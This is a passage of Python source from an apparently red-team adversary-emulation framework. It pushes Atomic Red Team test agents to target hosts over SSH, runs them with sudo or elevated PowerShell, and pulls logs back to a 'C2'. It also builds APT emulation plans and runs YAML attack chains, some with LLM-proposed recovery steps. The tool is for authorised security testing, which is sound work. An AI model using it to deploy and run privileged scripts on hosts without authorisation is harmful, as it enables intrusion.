                    username = self.params.get("username") or input("    [!] Enter the username: ")
                    password = self.params.get("password") or input("    [!] Enter the password: ")

        rhost = self.params["rhost"]
        sudo_pass = self.params.get("start_pass", "CHANGE_ME")
        print_msg("Deploying agent.")
        from core.hardening import set_sshpass_env

        _env = set_sshpass_env(password)
        if extension == ".sh":
            scp_args = [
                "sshpass",
                "-e",
                "scp",
                "-r",
                f"{tmp_path}/",
                f"{username}@{self.params['rhost']}:/tmp/lazyown_atomic_test",
            ]
            ssh_args = [
                "sshpass",
                "-e",
                "ssh",
                f"{username}@{self.params['rhost']}",
                f'cd /tmp/lazyown_atomic_test/ && chmod +x /tmp/lazyown_atomic_test/* && echo "{sudo_pass}" | sudo -S /tmp/lazyown_atomic_test/atomic_agent.sh',
            ]
        else:
            scp_args = [
                "sshpass",
                "-e",
                "scp",
                "-r",
                f"{tmp_path}/",
                f"{username}@{self.params['rhost']}:{win_drop_path}/",
            ]
            ssh_args = [
                "sshpass",
                "-e",
                "ssh",
                f"{username}@{self.params['rhost']}",
                "powershell.exe",
                "-Command",
                f"Start-Process powershell.exe -ArgumentList '-File', '{win_atomic_path}/atomic_agent.ps1' -Verb RunAs",
            ]

        subprocess.run(scp_args, shell=False, env=_env, check=False)
        exit_code = subprocess.run(ssh_args, shell=False, env=_env, check=False).returncode
        if line.startswith("web"):
            print_warn("Executing from web. avoid interaction.")
        else:
            input("    [!] Press enter to clean Red Operation: ")
        if extension == ".sh":
            clean_scp_args = [
                "sshpass",
                "-e",
                "scp",
                "-r",
                f"{tmp_path}/",
                f"{username}@{self.params['rhost']}:/tmp/lazyown_atomic_test",
            ]
            clean_ssh_args = [
                "sshpass",
                "-e",
                "ssh",
                f"{username}@{self.params['rhost']}",
                f'cd /tmp/lazyown_atomic_test/ && chmod +x /tmp/lazyown_atomic_test/* && echo "{sudo_pass}" | sudo -S /tmp/lazyown_atomic_test/atomic_clean_agent.sh',
            ]
        else:
            clean_scp_args = [
                "sshpass",
                "-e",
                "scp",
                "-r",
                f"{tmp_path}/",
                f"{username}@{self.params['rhost']}:{win_drop_path}/",
            ]
            clean_ssh_args = [
                "sshpass",
                "-e",
                "ssh",
                f"{username}@{self.params['rhost']}",
                "powershell.exe",
                "-Command",
                f"Start-Process powershell.exe -ArgumentList '-File', '{win_atomic_path}/atomic_clean_agent.ps1' -Verb RunAs",
            ]

        subprocess.run(clean_scp_args, shell=False, env=_env, check=False)
        exit_code = subprocess.run(clean_ssh_args, shell=False, env=_env, check=False).returncode

        # Transfer logs back to C2
        log_path = f"{tmp_path}/*.log"
        if extension == ".sh":
            log_scp_args = [
                "sshpass",
                "-e",
                "scp",
                f"{username}@{self.params['rhost']}:{log_path}",
                f"{sessions_path}/",
            ]
        else:
            log_scp_args = [
                "sshpass",
                "-e",
                "scp",
                f"{username}@{self.params['rhost']}:{win_atomic_path}/*.log",
                f"{sessions_path}/",
            ]
        subprocess.run(log_scp_args, shell=False, env=_env, check=False)

        if exit_code == 0:
            print_msg("Agent deployed and executed successfully.")
        else:
            print_error(f"Failed to synchronize files or agent. Exit code: {exit_code}")

    @cmd2.with_category("10. Command & Control")
    def do_attack_plan(self, line):
        """Execute a multi-step APT simulation plan.

        Usage:
            attack_plan <plan.yaml> [--platform linux] [--auto]

        The platform filter is mandatory for correct emulation: without
        it the first indexed test wins regardless of OS (Windows scripts
        for a Linux target). It defaults to the plan's own ``platforms:``
        entry (enriched playbooks) and must be passed explicitly for
        bare step lists. ``--auto`` executes generated scripts locally:
        only use it when the target IS this host.
        """
        playbook_dir = "playbooks"
        auto_mode = "--auto" in line
        line = line.replace("--auto", "").strip()
        forced_platform = ""
        if "--platform" in line:
            parts = line.split("--platform", 1)
            line = parts[0].strip()
            forced_platform = parts[1].strip().split()[0] if parts[1].strip() else ""

        if not line.strip():
            yaml_files = [f for f in os.listdir(playbook_dir) if f.endswith(".yaml") or f.endswith(".yml")]
            if not yaml_files:
                print_warn("No YAML playbooks found in the 'playbooks/' directory.")
                return

            print_msg("Available playbooks:")
            for i, file in enumerate(yaml_files):
                print(f"  [{i}] {file}")

            try:
                choice = int(input("Select a playbook number to execute: "))
                if choice < 0 or choice >= len(yaml_files):
                    print_warn("Invalid selection.")
                    return
                plan_file = os.path.join(playbook_dir, yaml_files[choice])
            except ValueError:
                print_warn("Invalid input. Please enter a number.")
                return
        else:
            user_path = line.strip()
            # If the user provided a path that already exists (relative or absolute), use it directly.
            # Otherwise fall back to looking inside playbook_dir.
            if os.path.exists(user_path):
                plan_file = user_path
            else:
                plan_file = os.path.join(playbook_dir, user_path)

        if not os.path.exists(plan_file):
            print_warn(f"Plan file not found: {plan_file}")
            return

        with open(plan_file) as f:
            plan = yaml.safe_load(f)

        steps = plan.get("steps", [])
        if not steps:
            print_warn("No steps defined in plan.")
            return

        platform = forced_platform
        if not platform:
            platform = str(plan.get("platform", "") or "").strip().lower()
        if not platform:
            declared = plan.get("platforms", []) or []
            if isinstance(declared, list) and declared:
                platform = str(declared[0]).strip().lower()
        if platform:
            try:
                from modules.atomic_resolver import normalize_platform

                platform = normalize_platform(platform)
            except ValueError:
                print_warn(f"Ignoring unknown platform: {platform}")
                platform = ""
        if not platform:
            print_warn("No --platform given and plan declares none: tests may target the wrong OS.")
        gen_args = f" --platform {platform}" if platform else ""

        print_msg(f"Executing APT plan: {plan.get('apt_name', 'Unnamed')}\n{plan.get('description', '')}")
        if auto_mode:
            print_warn("AUTO MODE: scripts execute on THIS host. Only use when target IS this host.")

        uploads = os.path.join(os.getcwd(), "sessions", "temp_uploads")
        run_started = time.time()

        for i, step in enumerate(steps):
            atomic_id = step.get("atomic_id")
            if not atomic_id:
                print_warn(f"Step {i + 1} missing atomic_id.")
                continue
            print_msg(f"Generating step {i + 1}: {atomic_id}")
            self.do_atomic_gen(f"{atomic_id}{gen_args}")
            if auto_mode:
                os.path.join(os.getcwd(), "sessions", f"atomic_test_{atomic_id}*")
                import fnmatch

                matches = []
                for root, _, files in os.walk(os.path.join(os.getcwd(), "sessions")):
                    for f in files:
                        if fnmatch.fnmatch(f, f"atomic_test_{atomic_id}*"):
                            matches.append(os.path.join(root, f))
                if matches:
                    latest = max(matches, key=os.path.getmtime)
                    print_msg(f"[auto] Executing {latest}...")
                    run_command(
                        f"bash {latest}"
                        if latest.endswith(".sh")
                        else f"powershell -ExecutionPolicy Bypass -File {latest}"
                    )
                else:
                    print_warn(f"[auto] No generated script found for {atomic_id}")

        # After generation, build ordered super-agent limited to the scripts
        # written during THIS run: reused staging from earlier plans must not
        # leak into the agent or flip its shell/powershell flavour.
        sessions_path = os.path.join(os.getcwd(), "sessions")
        tmp_path = "/tmp/lazyown_atomic_test"
        os.makedirs(tmp_path, exist_ok=True)

        fresh = [
            os.path.join(root, name)
            for root, _, files in os.walk(uploads)
            for name in files
            if os.path.getmtime(os.path.join(root, name)) >= run_started
        ]
        run_tests = sorted(p for p in fresh if os.path.basename(p).startswith("atomic_test_"))
        run_cleans = sorted(p for p in fresh if os.path.basename(p).startswith("atomic_clean_test_"))
        if not run_tests:
            print_warn("No test scripts were generated for this plan; agent not built.")
            return

        extension = select_agent_flavour(run_tests, platform)
        if not platform and any(p.endswith(".ps1") for p in run_tests) and any(p.endswith(".sh") for p in run_tests):
            print_warn(f"Plan mixes .sh and .ps1 tests; building the {extension} agent anyway.")

        test_scripts = [p for p in run_tests if p.endswith(extension)]
        clean_scripts = [p for p in run_cleans if p.endswith(extension)]

        if extension == ".sh":
            agent_lines = ["#!/bin/bash", "mkdir -p /tmp/lazyown_logs"]
            agent_lines += [f"/bin/bash {os.path.join(tmp_path, os.path.basename(script))}" for script in test_scripts]
            agent_lines.append("tar czf /tmp/lazyown_logs.tar.gz /tmp/lazyown_logs")

            clean_lines = ["#!/bin/bash"]
            clean_lines += [f"/bin/bash {os.path.join(tmp_path, os.path.basename(script))}" for script in clean_scripts]
        else:
            win_drop = str(self.params.get("backdoor_win_service_path", "") or "").replace("/", "\\").rstrip("\\")
            if not win_drop:
                print_warn("backdoor_win_service_path unset: assign it before building Windows agents.")
                return
            win_agent_path = f"{win_drop}\\lazyown_atomic_test"
            agent_lines = [
                f"Start-Process powershell.exe -ArgumentList '-File', '{win_agent_path}/{os.path.basename(script)}' -Verb RunAs"
                for script in test_scripts
            ]
            agent_lines.append(
                "Compress-Archive -Path C:\\ProgramData\\lazyown_logs\\* -DestinationPath C:\\ProgramData\\lazyown_logs.zip"
            )

            clean_lines = [
                f"Start-Process powershell.exe -ArgumentList '-File', '{win_agent_path}/{os.path.basename(script)}' -Verb RunAs"
                for script in clean_scripts
            ]

        with open(os.path.join(tmp_path, f"apt_agent{extension}"), "w") as f:
            f.write("\n".join(agent_lines))

        with open(os.path.join(tmp_path, f"apt_clean_agent{extension}"), "w") as f:
            f.write("\n".join(clean_lines))

        print_msg(f"APT agent created and ready at: {tmp_path}/apt_agent{extension}")
        print_msg(f"Cleanup agent created: {tmp_path}/apt_clean_agent{extension}")

    @cmd2.with_category("10. Command & Control")
    def do_apt_chain(self, line):
        """Run a fully YAML-administered APT chain with one command.

        Usage:
            apt_chain [chain] [target] [options]
            apt_chain list                      - every chain (valid, enabled)
            apt_chain show <chain>              - steps, defaults, extends
            apt_chain validate <chain>          - schema errors, step preview
            apt_chain enable <chain> | disable <chain>
            apt_chain checkpoints               - resumable runs
            apt_chain resume <run_id> [target]  - continue a checkpointed run
            apt_chain synth [playbook] [target] - synthesise a chain from facts
                [--techniques T1059.001,T1003]  - stage atomic_tests steps
                [--playbook NAME]               - lower a playbook into a chain

        Run options:
            --dry-run                resolve without executing
            --json                   machine-readable result + variables
            --var key=value          override a chain token (repeatable)
            --target HOST            target override (else rhost)
            --playbook NAME          playbook override
            --timeout SECONDS        chain wall clock (else chain YAML)
            --continue               keep going after any failure
            --step a,b               run only named steps
            --from-step id           run from id to the end
            --to-step id             run up to id (inclusive)
            --replan                 let the reactive engine insert steps
            --no-checkpoint          do not persist a resumable checkpoint

        The first token names a file in ``chains/`` (per-APT files like
        ``apt_rocke.yaml`` inherit the base ``apt_chain.yaml`` and only
        pin the playbook default). A bare playbook name falls back to
        its ``apt_<name>`` chain; anything else runs the base chain with
        that playbook. Target defaults to ``rhost``. Unknown flags fail
        loudly instead of being swallowed. Engagement facts discovered
        earlier (ports, services, creds) are injected as ``{...}`` tokens
        automatically when the fact store knows the target.
        """
        from cli.apt_chain_support import (
            adversarial_continue,
            build_adaptive_replanner,
            build_cli_approver,
            build_llm_recovery_chain,
            build_reactive_replanner,
            compose_replanners,
            parse_chain_args,
            render_admin,
            render_result,
            resolve_admin,
            resolve_invocation,
            select_step_ids,
        )
        from modules.chain_registry import get as get_chain
        from modules.chain_runner import ChainRunner
        from modules.chain_state import checkpoint_dir, load_checkpoint

        args = parse_chain_args(line)
        for problem in args.errors:
            print_error(f"[apt_chain] {problem}")
        if args.errors:
            return

        resume_state: dict | None = None
        if args.admin_action == "resume":
            if not args.admin_args:
                print_error("Usage: apt_chain resume <run_id> [target]")
                return
            args.resume_run_id = args.admin_args[0]
        elif args.admin_action:
            payload = resolve_admin(args)
            if args.json_out:
                print(json.dumps(payload, indent=2, default=str))
                return
            printers = {
                "msg": print_msg,
                "warn": print_warn,
                "error": print_error,
                "succ": print_succ,
            }
            for level, text in render_admin(payload, args.admin_action):
                printers.get(level, print_msg)(text)
            return

        target = (self.params.get("rhost", "") or "").strip()
        chain_name = args.chain_override or "apt_chain"
        playbook_override = args.playbook
        try:
            from modules.apt_playbooks import AptPlaybookEngine as playbook_engine

            known_playbooks = playbook_engine(playbook_dir="playbooks")
        except Exception:
            known_playbooks = None

        if args.resume_run_id:
            resume_state = load_checkpoint(checkpoint_dir(), args.resume_run_id)
            if not resume_state:
                print_error(f"[apt_chain] checkpoint not found: {args.resume_run_id} (see: apt_chain checkpoints)")
                return
            chain_name = str(resume_state.get("chain", "") or chain_name)
            if args.target:
                target = args.target
            elif resume_state.get("target"):
                target = str(resume_state["target"])

        if not resume_state:
            chain_name, target, playbook_override, disabled = resolve_invocation(
                args.positional,
                target_seed=target,
                preset_target=args.target,
                playbook_engine=known_playbooks,
                playbook_seed=args.playbook,
            )
            if disabled:
                print_warn(f"Chain disabled: {disabled}. Enable it: apt_chain enable {disabled}.")
                return
            target = (args.target or target).strip()
        if not target:
            print_warn("Usage: apt_chain [chain] [target] (no target and rhost unset).")
            return
        try:
            scope_check = getattr(self._resolve_shell() or self, "_scope_check", None)
        except Exception:
            scope_check = None
        if callable(scope_check) and not scope_check("apt_chain", target=target, force_offensive=True):
            return

        def _authorize_command(command: str) -> str:
            """Refuse a chain command that mentions an out-of-scope host."""
            if not callable(scope_check):
                return ""
            from core.command_scope import command_scope_refusal
            from core.scope_guard import ScopeMode, network_denied, network_in_scope, normalize_scope

            mode = ScopeMode.from_value(self.params.get("scope_enforcement"))
            entries = normalize_scope(self.params.get("scope"))
            deny_entries = normalize_scope(self.params.get("scope_deny"))

            def _check_host(host: str) -> str:
                try:
                    allowed = scope_check("apt_chain", target=host, force_offensive=True)
                except Exception as exc:
                    return f"scope check failed for {host}: {exc}"
                return "" if allowed else f"scope denied: {host}"

            def _check_network(network: str) -> str:
                if mode is ScopeMode.OFF or (not entries and not deny_entries):
                    return ""
                if deny_entries and network_denied(network, deny_entries):
                    return f"scope denied network: {network}"
                if mode is ScopeMode.ENFORCE and entries and not network_in_scope(network, entries):
                    return f"scope network {network} not authorized"
                return ""

            return command_scope_refusal(command, _check_host, _check_network)

        try:
            chain = get_chain(chain_name)
        except Exception as exc:
            print_warn(f"Chain registry unavailable: {exc}")
            chain = None
        if chain is None:
            print_warn(f"Chain not found or disabled: {chain_name}. See chains/ or the orchestrator Chains tab.")
            return
        wanted_ids, wanted_errors = select_step_ids(chain, args)
        for problem in wanted_errors:
            print_error(f"[apt_chain] {problem}")
        if wanted_errors:
            return
        if args.continue_all or args.adaptive:
            chain = adversarial_continue(chain)

        try:
            shell = self._resolve_shell() or self
        except Exception:
            shell = self

        tokens_map = {"target": target}
        tokens_map.setdefault("task_id", str(self.params.get("task_id", "") or ""))
        lhost = str(self.params.get("lhost", "") or "")
        lport = str(self.params.get("lport", "") or "")
        if lhost:
            tokens_map["lhost"] = lhost
        if lport:
            tokens_map["lport"] = lport
        if playbook_override:
            tokens_map["playbook"] = playbook_override
        try:
            from modules.chain_tokens import build_tokens as build_state_tokens

            discovered = build_state_tokens(target, self.params)
        except Exception:
            discovered = {}
        for name, value in discovered.items():
            tokens_map.setdefault(name, value)
        tokens_map.update(args.vars)

        total_timeout = args.timeout or float(chain.total_timeout or 0)
        checkpoint_path = None if args.no_checkpoint else checkpoint_dir()
        args_vars = ", ".join(f"{key}={value}" for key, value in args.vars.items()) or "-"
        if not args.json_out:
            print_msg(f"[apt_chain] chain={chain_name} target={target} vars={args_vars}")
        try:
            from cli.apt_chain_support import build_c2_approver
            from modules.chain_approval import approval_backend

            approver = (
                build_c2_approver(print_msg, chain_name=chain_name)
                if approval_backend() == "c2"
                else build_cli_approver(print_msg)
            )
        except Exception:
            approver = build_cli_approver(print_msg)
        runner = ChainRunner(
            chain,
            tokens=tokens_map,
            shell=shell,
            dry_run=args.dry_run,
            total_timeout=total_timeout,
            approver=approver,
            checkpoint_dir=checkpoint_path,
            run_id=args.resume_run_id,
            resume_state=resume_state,
            step_filter=wanted_ids,
            replanner=compose_replanners(
                [
                    build_adaptive_replanner() if args.adaptive else None,
                    build_reactive_replanner() if args.replan else None,
                ]
            ),
            authorize=_authorize_command,
        )
        result = runner.run()
        if not args.dry_run:
            try:
                from modules.chain_facts import spool_chain_outputs

                spooled = spool_chain_outputs(result)
                if spooled:
                    print_msg(f"[apt_chain] spooled {spooled} new fact(s) from captured output")
            except Exception as spool_exc:
                print_msg(f"[apt_chain] fact spool skip: {spool_exc}")
            if getattr(result, "chain_proven", False) and target:
                try:
                    from modules.chain_family import default_registry, family_signature
                    from modules.chain_synth import facts_for_target

                    registry = default_registry()
                    registry.record_win(family_signature(facts_for_target(target)), chain_name, target)
                except Exception:
                    pass
        if args.json_out:
            print(json.dumps(result.to_dict(), indent=2, default=str))
        else:
            for output_line in render_result(result):
                print_msg(output_line)
            if not result.ok and not args.dry_run:
                print_warn(f"[apt_chain] retry hint: retry chain {chain_name} --var key=value --sudo")
                print_warn(
                    "[apt_chain] --sudo authorizes elevated reruns (root-level effects); it prompts with the destructive-steps warning"
                )
            if args.replan and not result.ok and not args.dry_run:
                recovery = build_llm_recovery_chain(
                    result,
                    target=target,
                    task_id=str(self.params.get("task_id", "") or ""),
                )
                if recovery is not None:
                    print_msg(f"[apt_chain] LLM recovery: running {len(recovery.steps)} model-proposed step(s)")
                    recovery_runner = ChainRunner(
                        recovery,
                        tokens=tokens_map,
                        shell=shell,
                        total_timeout=300.0,
                        approver=approver,
                        checkpoint_dir=checkpoint_path,
                        authorize=_authorize_command,
                    )
                    recovery_result = recovery_runner.run()
                    for output_line in render_result(recovery_result):
                        print_msg(output_line)
        if not args.dry_run:
            try:
                from modules.outcome_bus import record_event

                sinks = [sink for step in result.steps for sink in (getattr(step, "sinks", []) or [])]
                insufficient = [
                    step_id
                    for step_id, verdict in (result.verdicts or {}).items()
                    if str(verdict) == "insufficient_data"
                ]
                event_kwargs: dict = {
                    "kind": "chain",
                    "target": target,
                    "host": target,
                    "task_id": str(self.params.get("task_id", "") or ""),
                    "title": f"chain {chain_name}",
                    "description": result.reason or f"{len(result.steps)} step(s) executed",
                    "severity": "medium",
                    "success": result.ok,
                    "shell": False,
                    "source": chain_name,
                    "artifacts": list(result.artifacts),
                    "metadata": {
                        "steps": [step.to_dict() for step in result.steps],
                        "branches": result.branches,
                        "run_id": result.run_id,
                        "refresh_report": True,
                        "insufficient_steps": insufficient,
                        "findings_gate": "blocked" if insufficient else "open",
                    },
                }
                if sinks:
                    event_kwargs["sinks"] = list(dict.fromkeys(sinks))
                record_event(**event_kwargs)
            except Exception:
                pass
        if result.aborted:
            return
        if result.run_id and checkpoint_path is not None:
            print_msg(f"[apt_chain] checkpoint: {checkpoint_path / (result.run_id + '.json')}")

    @cmd2.with_category("10. Command & Control")
    def do_chain_distill(self, line: str) -> None:
        """Turn one autonomous-loop trace into a reusable chain YAML.

        Usage:
            chain_distill <task>              Distill task tNNNN (dry report)
            chain_distill <task> --write      Validate and write chains/<name>.yaml
            chain_distill <task> --json       Machine-readable report
            chain_distill <task> --all        Include dropped rows in the listing
            chain_distill <task> --dir D      Search D instead of sessions/

        Sources: sessions/<dir>/exp_<task>.json plus traffic_<task>.jsonl.
        Kept steps carry lineage (intent id + digest) in the description.
        Generated chains start disabled; the operator owns the file.
        """
        import argparse
        import json as jsonlib

        parser = argparse.ArgumentParser(prog="chain_distill", add_help=False)
        parser.add_argument("task", nargs="?", default="")
        parser.add_argument("--write", action="store_true")
        parser.add_argument("--json", dest="json_out", action="store_true")
        parser.add_argument("--all", dest="verbose", action="store_true")
        parser.add_argument("--dir", dest="directory", default="")
        try:
            args = parser.parse_args(shlex.split(line))
        except SystemExit:
            return
        if not args.task:
            print_error("Usage: chain_distill <task> [--write] [--json] [--all] [--dir D]")
            return
        from modules.chain_distill import distill

        report = distill(
            args.task,
            sessions_dir=args.directory or None,
            write=bool(args.write),
        )
        if args.json_out:
            print(jsonlib.dumps(report.to_dict(), indent=2, default=str))
            return
        for output_line in report.render(verbose=bool(args.verbose)):
            print_msg(output_line)
        if args.write and report.path and not report.errors:
            print_msg(f"chain written and disabled: {report.path}")
        elif args.write and not report.path:
            print_warn("chain not written; see errors above")
        else:
            print_msg("dry run only (pass --write to persist chains/<name>.yaml)")

    @cmd2.with_category("10. Command & Control")
    def do_apt_playbook(self, line):
        """List, validate, and run APT playbooks based on public threat reports.

        Usage:
            apt_playbook list                  - Show available APT playbooks
            apt_playbook info <apt_name>       - Show phases and techniques
            apt_playbook validate <apt_name>   - Check atomic tests availability
            apt_playbook run <apt_name>        - Generate attack_plan.yaml
            apt_playbook report <apt_name>     - Write JSON report to sessions/

        Examples:
            apt_playbook list
            apt_playbook info apt29
            apt_playbook run apt28
        """
        import os

        from modules.apt_playbooks import AptPlaybookEngine

        engine = AptPlaybookEngine(playbook_dir="playbooks")
        parts = line.strip().split()
        if not parts:
            print_msg("Usage: apt_playbook <list|info|validate|run|report> [name]")
            return

        action = parts[0].lower()

        if action == "list":
            playbooks = engine.list_playbooks()
            if not playbooks:
                print_warn("No APT playbooks found. Add apt_*.yaml files to playbooks/")
                return
            print_msg(f"{'APT Name':<20} {'Aliases':<25} {'Platforms':<20} {'Phases':<8} {'Atomic':<8}")
            print_msg("-" * 85)
            for pb in playbooks:
                aliases = ", ".join(pb.get("aliases", [])[:2])
                platforms = ", ".join(pb.get("platforms", []))
                print_msg(
                    f"{pb['apt_name']:<20} {aliases:<25} {platforms:<20} {pb['phases']:<8} {pb['atomic_tests']:<8}"
                )

        elif action == "info":
            if len(parts) < 2:
                print_error("Usage: apt_playbook info <apt_name>")
                return
            pb = engine.get(parts[1])
            if not pb:
                print_error(f"Playbook '{parts[1]}' not found.")
                return
            print_msg(f"APT: {pb.apt_name}")
            print_msg(f"Aliases: {', '.join(pb.aliases)}")
            print_msg(f"Platforms: {', '.join(pb.platforms)}")
            print_msg(f"Sources: {', '.join(pb.source_urls)}")
            print_msg(f"Description: {pb.description}")
            print_msg("")
            for idx, phase in enumerate(pb.phases, 1):
                print_msg(f"  Phase {idx}: {phase.name}")
                print_msg(f"    Technique: {phase.technique_id} - {phase.technique_name}")
                print_msg(f"    Description: {phase.description}")
                if phase.atomic_tests:
                    print_msg("    Atomic Tests:")
                    for t in phase.atomic_tests:
                        mode = "manual" if t.manual else "auto"
                        print_msg(f"      - {t.atomic_id} ({mode}) {t.name}")
                if phase.caldera_abilities:
                    print_msg("    CALDERA Abilities:")
                    for a in phase.caldera_abilities:
                        print_msg(f"      - {a.ability_id} {a.name}")
                if phase.detection_hints:
                    print_msg("    Detection Hints:")
                    for h in phase.detection_hints:
                        print_msg(f"      > {h}")

        elif action == "validate":
            if len(parts) < 2:
                print_error("Usage: apt_playbook validate <apt_name>")
                return
            pb = engine.get(parts[1])
            if not pb:
                print_error(f"Playbook '{parts[1]}' not found.")
                return
            atomic_path = os.path.join("external", ".exploit", "atomic-red-team", "atomics")
            result = engine.validate(pb, atomic_path=atomic_path)
            print_msg(f"Validation for {result['apt_name']}:")
            print_msg(f"  Phases: {result['phases']}")
            print_msg(f"  Atomic tests found: {result['atomic_tests_found']}")
            print_msg(f"  Atomic tests missing: {result['atomic_tests_missing']}")
            if result["missing"]:
                print_warn("Missing tests (clone/update Atomic Red Team):")
                for m in result["missing"]:
                    print_warn(f"    - {m['atomic_id']} ({m['name']})")

        elif action == "run":
            if len(parts) < 2:
                print_error("Usage: apt_playbook run <apt_name>")
                return
            pb = engine.get(parts[1])
            if not pb:
                print_error(f"Playbook '{parts[1]}' not found.")
                return
            plan_name = f"attack_plan_{pb.apt_name.lower().replace(' ', '_')}.yaml"
            plan_path = os.path.join("playbooks", plan_name)
            engine.generate_attack_plan(pb, output_path=plan_path)
            print_msg(f"Playbook generated. Execute with: attack_plan {plan_name}")

        elif action == "report":
            if len(parts) < 2:
                print_error("Usage: apt_playbook report <apt_name>")
                return
            pb = engine.get(parts[1])
            if not pb:
                print_error(f"Playbook '{parts[1]}' not found.")
                return
            report_path = os.path.join("sessions", f"apt_report_{pb.apt_name.lower().replace(' ', '_')}.json")
            engine.report_json(pb, output_path=report_path)

        else:
            print_error(f"Unknown action: {action}. Use list, info, validate, run, report.")

    @cmd2.with_category("10. Command & Control")
    def do_mitre_test(self, line):
        """
        Interacts with the MITRE ATT&CK framework using the STIX 2.0 format.

        This function connects to a locally cached or downloaded ATT&CK dataset in STIX 2.0 format.
        It allows the user to explore tactics, techniques, and procedures (TTPs) and filter them
        based on specific criteria, such as platform or tactic.

        Parameters:
            line (str): User input, which may specify filters or actions, such as a tactic name or technique ID.

        Usage:
            mitre_test list             # Lists all tactics and techniques
            mitre_test tactic <name>    # Lists techniques for a specific tactic
            mitre_test technique <id>   # Shows details of a specific technique
        """
        try:
            mitre_repo = "https://github.com/mitre-attack/attack-stix-data.git"
            mitre_path = os.path.join("external", ".exploit", "mitre")
            enterprise_attack_path = os.path.join(mitre_path, "enterprise-attack", "enterprise-attack-16.1.json")

            if not os.path.exists(mitre_path):
                print_warn("MITRE ATT&CK repository not found. Cloning...")
                os.makedirs(mitre_path, exist_ok=True)
                self.cmd(f"git clone {mitre_repo} {mitre_path}")
                print_msg("Repository cloned successfully.")

            if not os.path.exists(enterprise_attack_path):
                print_warn("Error: Enterprise ATT&CK dataset not found in the cloned repository.")
                print_warn("Please verify the repository structure.")
                return

            print_msg("MITRE ATT&CK dataset ready. Performing analysis...")

            with open(enterprise_attack_path) as f:
                attack_data = json.load(f)

            attack_store = MemoryStore(stix_data=attack_data)
            self.logcsv(f"mitre_test {line}")
            args = line.split()
            if not args:
                print_msg("Usage: mitre_test <list|tactic|technique> [arguments]")
                return

            command = args[0]

            if command == "list":
                tactics = attack_store.query([Filter("type", "=", "x-mitre-tactic")])
                techniques = attack_store.query([Filter("type", "=", "attack-pattern")])
                print_msg("Tactics:")
                for tactic in tactics:
                    print_msg(f"- {tactic['name']}")
                print_msg("\nTechniques:")
                for technique in techniques:
                    print_msg(f"- {technique['name']} (ID: {technique['id']})")

            elif command == "tactic":
                if len(args) < 2:
                    print_warn("Usage: mitre_test tactic <name>")
                    return
                tactic_name = " ".join(args[1:])
                tactic = next(
                    (
                        t
                        for t in attack_store.query([Filter("type", "=", "x-mitre-tactic")])
                        if t["name"].lower() == tactic_name.lower()
                    ),
                    None,
                )
                if not tactic:
                    print_warn(f"Tactic '{tactic_name}' not found.")
                    return

                techniques = attack_store.query(
                    [
                        Filter("type", "=", "attack-pattern"),
                        Filter("kill_chain_phases.phase_name", "=", tactic["x_mitre_shortname"]),
                    ]
                )
                print_msg(f"Techniques for tactic '{tactic_name}':")
                for technique in techniques:
                    print_msg(f"- {technique['name']} (ID: {technique['id']})")

            elif command == "technique":
                if len(args) < 2:
                    print_warn("Usage: mitre_test technique <id>")
                    return
                technique_id = args[1]
                technique = next(
                    (t for t in attack_store.query([Filter("type", "=", "attack-pattern")]) if technique_id in t["id"]),
                    None,
                )
                if not technique:
                    print_warn(f"Technique '{technique_id}' not found.")
                    return

                print_msg(f"Technique: {technique['name']}")
                print_msg(f"Description: {technique.get('description', 'No description available.')}")
                print_msg(f"Platforms: {', '.join(technique.get('x_mitre_platforms', []))}")
                print_msg(f"Data Sources: {', '.join(technique.get('x_mitre_data_sources', []))}")
                print_msg(f"More Info: {technique.get('external_references', [{}])[0].get('url', 'N/A')}")

            else:
                print_msg("Unknown command. Use 'list', 'tactic', or 'technique'.")
        except Exception as e:
            print_error(f"Error: {e}")

    @cmd2.with_category("10. Command & Control")
    def do_generate_playbook(self, line):
        """
        Generates a playbook that integrates Atomic Red Team tests and MITRE ATT&CK techniques.

        This function creates a playbook by combining tests from the Atomic Red Team repository
        and techniques from the MITRE ATT&CK framework. The playbook includes detailed information
        about each test and technique, making it a comprehensive resource for emulating adversary
        behaviors.

        Parameters:
        line (str): Command-line arguments for specifying the playbook name and optional filters.
                    The filters can be applied to various attributes of the tests and techniques,
                    including but not limited to:
                    - name: Filter by the name of the test or technique.
                    - description: Filter by keywords in the description of the test or technique.
                    - mitre_id: Filter by the MITRE ATT&CK technique ID.
                    - platforms: Filter by the supported platforms (e.g., windows, linux, macos).
                    - tactic: Filter by the MITRE ATT&CK tactic associated with the technique.
                    - data_sources: Filter by the data sources mentioned in the technique.
                    - defensive_measures: Filter by the defensive measures mentioned in the technique.
                    - examples: Filter by examples mentioned in the technique.
                    - references: Filter by references or URLs mentioned in the technique.
                    - related_techniques: Filter by related techniques mentioned in the technique.
                    - mitigations: Filter by mitigations mentioned in the technique.

        Returns:
        None

        Example Usage:
        do_generate_playbook("ExamplePlaybook persistence lateral_movement windows")
        This command will generate a playbook named "ExamplePlaybook" that includes tests and
        techniques related to "persistence", "lateral_movement", and the "windows" platform.
        """
        # Define paths
        atomic_repo = "https://github.com/redcanaryco/atomic-red-team.git"
        atomic_path = os.path.join("external", ".exploit", "atomic-red-team")
        atomic_yaml_path = os.path.join(atomic_path, "atomics")
        mitre_repo = "https://github.com/mitre-attack/attack-stix-data.git"
        mitre_path = os.path.join("external", ".exploit", "mitre")
        enterprise_attack_path = os.path.join(mitre_path, "enterprise-attack", "enterprise-attack-16.1.json")
        playbook_dir = "playbooks"

        # Clone or update repositories if necessary
        if not os.path.exists(atomic_path):
            print_warn("Atomic Red Team repository not found. Cloning...")
            self.cmd(f"git clone {atomic_repo} {atomic_path}")
            print_msg("Repository cloned successfully.")
        else:
            command = f"cd {atomic_path} && git pull"
            print_msg("Try to update...")
            self.cmd(command)

        if not os.path.exists(mitre_path):
            print_warn("MITRE ATT&CK repository not found. Cloning...")
            os.makedirs(mitre_path, exist_ok=True)
            self.cmd(f"git clone {mitre_repo} {mitre_path}")
            print_msg("Repository cloned successfully.")

        if not os.path.exists(enterprise_attack_path):
            print_warn("Error: Enterprise ATT&CK dataset not found in the cloned repository.")
            print_warn("Please verify the repository structure.")
            return

        # Load MITRE ATT&CK data
        with open(enterprise_attack_path) as f:
            attack_data = json.load(f)

        attack_store = MemoryStore(stix_data=attack_data)

        # Parse command-line arguments
        args = line.split()
        if not args:
            print_msg("Usage: generate_playbook <name> [filters]")
            return

        playbook_name = args[0]
        filters = args[1:]

        # Create playbook directory if it doesn't exist
        if not os.path.exists(playbook_dir):
            os.makedirs(playbook_dir)

        # Define the playbook structure
        playbook = {"apt_name": playbook_name, "description": f"Playbook generated for {playbook_name}", "steps": []}

